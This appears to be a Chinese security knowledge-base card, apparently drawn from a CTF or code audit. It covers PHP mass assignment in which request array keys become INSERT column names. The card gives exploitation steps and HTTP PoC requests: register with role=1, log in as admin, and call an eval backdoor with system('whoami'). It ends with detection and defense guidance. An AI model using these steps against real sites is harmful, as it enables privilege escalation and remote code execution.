---
id: web-generic-auth-register-insert-array-keys-role-admin
title: PHP 注册接口 array_keys 拼 INSERT 列名（请求数组键即列名）：附加 role=1 字段创建管理员，登录写 $_SESSION['role'] 后访问条件门控 eval 后门
type: scenario
domain: web
path: web/generic/auth
technique: register-array-keys-insert-column-injection-role-escalation
tags:
- web
- auth
- mass-assignment
- privilege-escalation
- column-injection
- php
- register
- session
- role
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1329
  verified_at: '2026-12-16T18:50:24+08:00'
  notes: 已对照原文全文与9张图片核对：lib_common.php 的 $data=array_merge($_POST,$_GET)、register.php 的 $data['password']=User::encodePassword(...) 与 User::insertuser($data)、insertuser 用 implode(',',array_keys($data)) 拼列名、implode("','",array_values($data)) 拼值、login.php 的 $_SESSION['role']=User::getRoleByName、shell.php 的 if($_SESSION['role']==1){eval($_POST[1]);}、数据库截图 role=1/role=0 与 status=1 均与原文一致。已修正一处失效 wikilink：zzzcms 数组注入卡引用改为真实卡 id web-php-sqli-zzzcms-sms-list-db-delete-nested-array-key。原文未标注受影响版本，未设置；无 sources/URL/作者/文章ID，无赛事名。
url: /docs/web/generic/auth/web-generic-auth-register-insert-array-keys-role-admin/
draft: false
kb_aliases:
- 注册接口列名注入
- array_keys 拼 INSERT 列名
- 注册追加 role=1
- 注册数组键任意字段
- insertuser 列名注入
- PHP 注册 mass assignment
- 请求数组整体拼 SQL 插入
- role=1 注册管理员
- $_SESSION['role'] 门控 eval
---

## 一句话结论

注册/新增用户接口把整个请求数组合并成 `$data = array_merge($_POST,$_GET)` 后交给 `insertuser($data)`，而 SQL 直接写为 `insert into user(`.implode(",",array_keys($data)).`) values ('".implode("','",array_values($data))."')`：请求参数的键名成为 INSERT 列名、值成为列值。注册普通账号时在表单外追加 `role=1`（管理员角色值）即可插入一条管理员记录；`login.php` 登录成功后执行 `$_SESSION['role'] = User::getRoleByName($user)` 从数据库读出 1，随后只以 `$_SESSION['role']==1` 为条件保护的隐藏 `shell.php` 中 `eval($_POST[1])` 即可直接执行代码（WebShell）。

## 原理

- **请求数组进入 SQL**：公共库 `$data = array_merge($_POST,$_GET)`。`register.php` 中 `$data["password"] = User::encodePassword($data['password']); $res = User::insertuser($data);`。
- **列名/值都来自数组**：`insertuser($data)` 的 SQL 为：

  ```php
  $sql = "insert into user(".implode(",",array_keys($data)).") values ('".implode("','",array_values($data))."')";
  ```

  `array_keys($data)` 直接做列名列表、`array_values($data)` 直接做值列表，没有字段白名单，也没有把 `role` 重置为默认值。攻击者额外提交一个 `role` 参数，就等价于向 SQL 加入列 `role` 并在该列写入 1：`insert into user(name,password,role) values ('...','...','1')`。
- **角色语义与登录会话**：`user` 表中 `role` 为角色字段（管理员 `role=1`，普通用户 `role=0`，`status=1` 启用）。`login.php` 在 `User::check($user,$pass)` 通过后设置 `$_SESSION['user']` 与 `$_SESSION['role'] = User::getRoleByName($user)`，而 `getRoleByName` 从数据库用户记录读取 `role`——新注册的 `role=1` 账号一登录就得到管理员会话，而不是由前端决定。
- **条件后门**：只判断 `$_SESSION['role'] == 1` 的隐藏/敏感功能随之可访问。原文的 `shell.php`：

  ```php
  session_start();
  if ($_SESSION['role'] == 1) {
      eval($_POST[1]);
  }
  ```

  POST 参数名为 `1`，值即被 `eval` 的 PHP 代码；管理员会话下 `POST 1=system('whoami');` → RCE，可继续写 WebShell。
- **为何属于 mass assignment/列名注入**：根因是「注册接口用请求数组整体决定可写入列」，用户可控的不只是值，还包括列名（键名）。与 ORM/DTO 的 role 字段批量赋值同类；此处是 PHP 手写 SQL 的 `array_keys/array_values + implode` 拼接，使请求中任何键都能变成列（`role`、`status`、`id` 等），是自建 insert 函数的常见审计点。
- **附带条件**：`array_merge($_POST,$_GET)` 中同名键 GET 覆盖 POST（后者覆盖前者），URL 同名 GET 参数会覆盖 POST 字段；`password` 被服务端覆盖为 `encodePassword($data['password'])`，其它字段照原样入库；`user` 表若有 NOT NULL 且无默认值的必填列需同时补齐（如 `name`、`password`，可能还需 `create_time`/`status`）。若注册还要求 `status=1` 也一并提交。
- **边界**：若注册接口/insertuser 有字段白名单、过滤 `role` 键，或服务端强制新用户 `role=0`，则无法用此方式提权；若管理员判定不读数据库或没有以 session role 为门控的敏感点，也只能拿到普通账号。`shell.php` 的 `eval($_POST[1])` 是本题环境中已存在的后门文件（代码审计发现），实战中需先审计定位。

## 触发条件

- 存在自注册/新增用户接口，且请求数据被整体传入类似 `insertuser($data)` 的函数（`$data` 来自 `array_merge($_POST,$_GET)` 或整个请求数组）。
- INSERT 语句的列名/值由 `array_keys($data)`/`array_values($data)`（或等价 foreach 键值拼接）直接生成，用户可控制额外键名。
- `user` 表存在角色列（如 `role`、`is_admin`、`groupid`、`userType`）且管理员值可猜（如 1）或可枚举。
- 登录成功后会把数据库记录中的角色写入会话/凭证（`$_SESSION['role']=User::getRoleByName($user)`）；存在仅用该会话角色判断的敏感入口/隐藏后门（如 `if($_SESSION['role']==1){ eval($_POST[1]); }`）。
- 注册接口可匿名访问或有普通会话即可访问；数据库必填字段可由请求参数满足（如 name/password，必要时 status）。

## 利用步骤

1. 代码审计：定位 `register.php` 等接口，确认 `$data = array_merge($_POST,$_GET)`、`User::insertuser($data)` 及 SQL 使用 `implode(",",array_keys($data))`/`implode("','",array_values($data))`；确认没有白名单/role 重置。
2. 查看数据库 `user` 表列（name/password/create_time/role/status 等）和管理员角色值（role=1），以及 `login.php` 的 `$_SESSION['role']=User::getRoleByName($user)` 与 `shell.php` 的 `$_SESSION['role']==1` 判断。
3. 提交注册请求时在正常字段外追加 `role=1`（按需同时带 `status=1` 或其它 NOT NULL 字段）：`name=attacker&password=Passw0rd%21&role=1`。服务端生成并执行 `insert into user(name,password,role) values ('attacker','<hash>','1')`，新账号具备管理员角色。
4. 用该账号登录：`user=attacker&pass=Passw0rd%21`；登录成功后 `$_SESSION['role']` 等于数据库里的 1。
5. 访问隐藏后门/敏感功能：`POST /shell.php`，body `1=system('whoami');`（参数名 `1`，`eval($_POST[1])` 直接执行）→ 命令回显；可写入 WebShell 或反弹 shell 维持权限。
6. 若目标不存在 `shell.php`，则用管理员会话访问后台其它功能（文件管理/模板/发布等）继续利用。

## PoC

```http
# 1) 注册时追加 role=1（原表单只应有 name/password；键名 role 被拼进 INSERT 列名）
POST /register.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

name=attacker&password=Passw0rd%21&role=1

# 生成的 SQL 形态（password 经 encodePassword 后再入库）
# insert into user(name,password,role) values ('attacker','<md5(password . SECRET)>','1')

# 2) 登录：login.php 校验成功后从数据库取 role 写入 session
POST /login.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

user=attacker&pass=Passw0rd%21

# 3) 管理员会话访问条件后门（eval($_POST[1])）
POST /shell.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<attacker_session>
Content-Type: application/x-www-form-urlencoded

1=system('whoami');
```

```sql
-- 结构等价示意：列名来自 array_keys($data)，值来自 array_values($data)
insert into user(name,password,role) values ('attacker','<hash>','1');
```

## 变体与关联

- **同类批量赋值（role 字段可控）**：[[web-generic-auth-user-create-role-mass-assignment-admin]]（JSON API 用户创建 role 字段）、[[web-java-framework-spring-requestbody-mass-assignment-privilege-escalation]]、[[web-generic-auth-roleid-roleids-parameter-tampering-admin]]、[[web-golang-harbor-cve-2019-16097-has-admin-role-register-privesc]]、[[web-generic-auth-unauth-user-create-admin-takeover]]；本卡新增点是**请求数组键名直接拼 INSERT 列名（array_keys/array_values）**的 PHP 手写 SQL 形态。
- **数组注入同类**：[[web-generic-sqli-thinkphp5-parsedata-inc-dec-array-injection]]、[[web-php-sqli-zzzcms-sms-list-db-delete-nested-array-key]]；数组键/结构原样进入 SQL 时同类。
- **会话角色门控后门**：`if ($_SESSION['role'] == 1) { eval($_POST[1]); }` 属于“条件型一句话后门”，只对管理员开放 eval；审计特征与普通 eval webshell 相同（搜 `eval($_POST[`、`assert(`）。
- **变体字段名**：`role=1` 可换 `is_admin=1`、`admin=1`、`groupid=1`、`userType=1`、`status=1` 等目标应用的权限字段；也可利用批量赋值追加 `id=1` 覆盖管理员（若表允许）或改其它用户；`array_merge($_POST,$_GET)` 时可利用 GET 覆盖 POST 的特性绕过按 POST 的校验。
- **边界**：服务端白名单或显式 `unset($data['role'])`、强制 `role=0`、字段禁用、没有 session-role 门控的敏感功能，则链不成立。

## 检测与防御

- **检测**：
  - 审计：搜索 `implode(",",array_keys($data))`（及 foreach 拼接列名）配合 `insert into` 的写法；注册接口是否对请求数组做白名单；检查 `role`、`is_admin`、`status`、`groupid`、`id` 等权限字段是否来自请求。
  - 流量：注册/新增请求出现正常表单外字段（`role`、`status` 等）；注册后新账号立即登录并访问后台/隐藏页、低权限账号访问管理员接口；`shell.php` 类文件名与 `eval($_POST[1])` 等。
  - 日志：SQL 日志中出现带 `role=1` 的异常新账号 INSERT；新账号迅速触发管理员功能。
- **防御**：
  - 注册/新增接口使用固定字段白名单（如 `$allowed = ['name','password']`），只取白名单字段；服务端强制默认 `role=0`、`status=1`；不要把整个 `$_POST/$_GET` 合并数组交给 insert；
  - 禁止 SQL 列名/表名来自用户输入；用参数化/预处理语句，列名用静态常量列表；
  - 登录后权限以服务端查询为准并做集中鉴权（RBAC），不要仅凭可由注册写入的 session 值判断；
  - 清理隐藏 `shell.php` 等 `eval($_POST[...])` 后门与 assert 类代码；代码审计 + 文件完整性监控；
  - WAF 拦截注册请求中的异常权限字段。
